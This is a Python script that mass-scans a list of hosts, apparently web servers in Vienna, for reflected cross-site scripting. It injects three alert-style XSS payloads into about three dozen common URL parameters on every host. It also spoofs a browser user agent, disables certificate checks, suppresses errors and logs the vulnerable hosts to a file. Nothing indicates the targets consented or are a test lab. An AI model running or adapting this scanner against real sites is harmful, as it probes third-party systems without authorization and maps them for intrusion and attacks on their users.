import json, requests, urllib3, time, re, os
from urllib.parse import urljoin, urlparse

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
hosts = json.load(open('/tmp/wien_hosts_filtered.json'))
print(f"Scanning {len(hosts)} Wien hosts for XSS...")

# XSS payloads to test in URL params
xss_payloads = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "'><svg onload=alert(1)>",
]

# Common params to fuzz
common_params = ["q", "search", "s", "query", "keyword", "name", "id", "page", "url", "redirect", "next", "return", "callback", "lang", "type", "action", "view", "template", "file", "path", "dir", "sort", "order", "filter", "category", "title", "message", "text", "content", "data", "value", "key", "token", "ref", "source", "target"]

results = []
found = 0
for i, host in enumerate(hosts):
    base_url = f"https://{host}/"
    try:
        r = requests.get(base_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
        if r.status_code != 200:
            continue
        # Check if any XSS payload reflects in the page
        for payload in xss_payloads:
            for param in common_params:
                test_url = f"{base_url}?{param}={requests.utils.quote(payload)}"
                try:
                    r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                    if payload in r2.text or payload.replace("<", "&lt;") not in r2.text and payload in r2.text:
                        # Check if payload is reflected unencoded
                        if "<script>alert(1)</script>" in r2.text or "<img src=x onerror=alert(1)>" in r2.text or "<svg onload=alert(1)>" in r2.text:
                            results.append({"host": host, "param": param, "payload": payload, "url": test_url})
                            found += 1
                            print(f"  [HOT] {host} ?{param}= {payload}")
                except:
                    pass
    except:
        pass
    if (i+1) % 100 == 0:
        print(f"  Scanned {i+1}/{len(hosts)}, found: {found}", flush=True)

print(f"\nTotal found: {found}")
json.dump(results, open('/tmp/wien_xss_results.json','w'), indent=2)
